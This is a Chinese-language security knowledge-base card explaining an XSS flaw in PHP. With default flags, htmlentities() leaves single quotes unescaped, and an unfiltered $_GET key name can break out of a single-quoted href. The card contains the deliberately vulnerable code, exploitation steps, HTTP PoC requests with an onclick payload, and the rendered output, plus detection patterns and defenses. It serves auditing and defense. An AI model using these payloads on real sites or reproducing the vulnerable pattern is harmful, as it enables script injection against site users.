---
id: web-generic-xss-htmlentities-ent-compat-get-key-attribute-breakout
title: htmlentities 默认 flags(ENT_COMPAT) 不转义单引号：单引号 href 属性里借未过滤的 $_GET 键名注入 onclick 事件 XSS
type: scenario
domain: web
path: web/generic/xss
technique: htmlentities-ent-compat-single-quote-href-attribute-get-key-xss
tags:
- xss
- php
- htmlentities
- ent-compat
- output-encoding
- attribute-context
- event-handler
- href
- get-key
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1430
  verified_at: '2026-12-20T15:36:46+08:00'
  notes: 已对照原文与图01/03核对：题目代码第3-5行 foreach 仅 intval($value) 保留 $key、array_map 拼 key=value、implode('&')、第13-14行 echo <a href='/images/size.php?'.htmlentities($query).'>；payload a'onclick%3dalert(1)%2f%2f=c 借 %3d 让键名含 =，原文截图演示为 $query=$_GET['query'] 简化形态弹 alert(1)；已修正卡内原代码形态经 intval 后应为 onclick=alert(1)//=0 的细节；htmlentities 默认 ENT_COMPAT 不转单引号与原文一致；无比赛/项目名。未实测。
url: /docs/web/generic/xss/web-generic-xss-htmlentities-ent-compat-get-key-attribute-breakout/
draft: false
kb_aliases:
- htmlentities 单引号绕过
- htmlentities 默认参数 XSS
- ENT_COMPAT 单引号逃逸
- GET 参数名注入 XSS
- $_GET 键名未过滤
- href 属性 onclick 注入
- htmlentities single quote attribute breakout
---

## 一句话结论

PHP `htmlentities($s)` 不传第二个参数时默认 flags 为 `ENT_COMPAT | ENT_HTML401`，只转义双引号、**不转义单引号**；当输出落在单引号包裹的 HTML 属性里（如 `<a href='...'>`），一个 `'` 就能提前闭合属性并注入 `onclick` 等事件处理器。本例还叠加了一个输入侧疏忽：`$_GET` 遍历时只对 value 做 `intval()`，**参数名（key）原样保留**，攻击者把 payload 放进 URL 参数名即可随重组的查询串回显进 href。

## 原理

- `htmlentities()` 的第二个参数 flags 决定引号是否转义：PHP 8.1 之前的默认值是 `ENT_COMPAT | ENT_HTML401`——`ENT_COMPAT` 只把双引号 `"` 转成 `&quot;`，`ENT_QUOTES` 才同时把单引号 `'` 转成 `&#039;`，`ENT_NOQUOTES` 则两种引号都不转。
- 漏洞代码形态：
  ```php
  $sanitized = [];
  foreach ($_GET as $key => $value) {
      $sanitized[$key] = intval($value);          // 只处理 value，key 原样保留
  }
  $queryParts = array_map(function ($key, $value) {
      return $key . '=' . $value;
  }, array_keys($sanitized), array_values($sanitized));
  $query = implode('&', $queryParts);
  echo "<a href='/images/size.php?" . htmlentities($query) . "'>link</a>";
  ```
- 两处缺陷叠加：① `intval()` 只作用在 `$value`，URL 参数名 `$key` 未经任何处理就被拼回 `$query`；② 输出模板把 `htmlentities($query)` 放进**单引号** href 属性，而 `htmlentities` 默认 flags 恰恰不转义单引号。
- 提交 `?a'onclick%3dalert(1)%2f%2f=c`（键内的 `=` 必须编码成 `%3d`：PHP 先按原始串第一个字面 `=` 切分、再对键/值 URL 解码，故解码后的键名仍可含 `=`）：参数名是 `a'onclick=alert(1)//`、值是 `c`，值经 `intval('c')=0`，重组后 `$query = a'onclick=alert(1)//=0`，`htmlentities` 原样放行单引号，页面输出：
  ```html
  <a href='/images/size.php?a' onclick=alert(1)//=0'>link</a>
  ```
  `'` 提前闭合 `href` 属性，`onclick=alert(1)//=0` 被 HTML 解析为新属性；未加引号的属性值里，JS 的 `//` 把后面的 `=0'` 注释掉，点击链接仍执行 `alert(1)`。
- 更简的等价回显形态（`$query = $_GET['query']; echo "<a href='/images/size.php?" . htmlentities($query) . "'>link</a>";`）可以直接把 payload 放在参数值里：`?query=a'onclick=alert(1)//=c`。
- 为什么常被忽略：开发者把 `htmlentities()` 当成通用 XSS 过滤，但引号转义范围由 flags 决定，单引号属性上下文里默认调用等于没过滤单引号；且 HTML 转义只对 HTML 上下文有意义，不能替代按输出上下文编码。

## 触发条件

- PHP 调用 `htmlentities($s)` 未显式传 `ENT_QUOTES`（默认 `ENT_COMPAT`），或显式传了 `ENT_COMPAT` / `ENT_NOQUOTES`。
- 用户可控内容被拼进**单引号**包裹的 HTML 属性值（本例为 `<a href='...'>`）。
- 存在能把单引号带进输出的输入通道；本例中值是 `intval()` 过的，但 `$_GET` 的**键名**未处理，经 `key=value` 重组后进入输出。

## 利用步骤

1. 代码审计：找 `htmlentities(` 未带 `ENT_QUOTES` 的输出点，确认所在属性用单引号包裹。
2. 确认注入通道：若参数值被 `intval()`、类型转换或白名单处理，改把 payload 放进 **URL 参数名**（`$_GET` 键名）里。
3. 构造 `' onclick=alert(1)//`；`//` 用来注释掉模板自带的属性闭合引号及后续标签尾巴。
4. 请求 `/?a'onclick%3dalert(1)%2f%2f=c`（URL 编码 `%27`、`%3d`、`%2f%2f`），原代码形态响应出现 `<a href='/images/size.php?a' onclick=alert(1)//=0'>link</a>`（值 `c` 被 intval 成 0），点击链接触发弹窗。

## PoC

```text
# 原代码形态：payload 放在 URL 参数名里（值任意）
GET /?a'onclick%3dalert(1)%2f%2f=c HTTP/1.1
Host: target

# 简化回显形态：payload 放在参数值里
GET /?query=a'onclick%3dalert(1)%2f%2f=c HTTP/1.1
Host: target
```

响应关键片段（原代码形态，值 `c` 经 intval 变 0）：

```html
<a href='/images/size.php?a' onclick=alert(1)//=0'>link</a>
```

简化回显形态（`$query = $_GET['query']` 不 intval，与原文截图一致）：

```html
<a href='/images/size.php?a'onclick=alert(1)//=c'>link</a>
```

点击 `link` 即执行 `alert(1)`。

## 变体与关联

- 变体：`htmlentities($s, ENT_COMPAT)`、`htmlspecialchars($s)`（PHP < 8.1 默认同为 `ENT_COMPAT | ENT_HTML401`）在单引号属性上下文同样可被 `'` 逃逸；属性用双引号包裹时改用 `"` 逃逸；`ENT_NOQUOTES` 时两种引号都能逃逸。
- 变体：只转换/过滤 value、漏掉数组键（如本例 `intval($value)` 不碰 `$key`）是代码审计常见疏忽；任何 `key` 被拼回输出的地方都值得检查。
- 关联：[[web-generic-xss-htmlspecialchars-single-quote-attribute]]（htmlspecialchars 默认 flags 同源问题，`<input value='...'>` 上下文）；[[web-generic-xss-auto-trigger-tag-event-vectors]]（无自动触发条件时可换的事件向量）。
- 边界：PHP 8.1 起 `htmlentities()` / `htmlspecialchars()` 默认 flags 改为 `ENT_QUOTES | ENT_SUBSTITUTE | ENT_HTML401`，不传 flags 的默认调用不再漏单引号；显式传 `ENT_COMPAT` / `ENT_NOQUOTES` 仍会触发。CSP 禁用内联事件处理器时本 payload 失效。

## 检测与防御

- 检测（代码审计）：搜索 `htmlentities(` / `htmlspecialchars(` 调用是否显式带 `ENT_QUOTES`；模板中单引号包裹属性且拼接变量；`foreach ($_GET/$_POST ...)` 只处理 value 不处理 key。
- 检测（流量/日志）：参数名或值中出现 `'on...=`、`"on...=`、`%27on`、`//` 等属性注入特征；响应中出现 `' onclick=` 这类未转义单引号闭合。
- 防御：按输出上下文编码，HTML 属性统一用 `htmlentities($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8')`（或由模板引擎自动转义）；属性统一用双引号；数组键名同样要白名单化，不可信任；升级到 PHP 8.1+。
- 防御：部署 CSP，`script-src` 不带 `unsafe-inline`（使用 nonce/hash），禁用内联事件处理器。
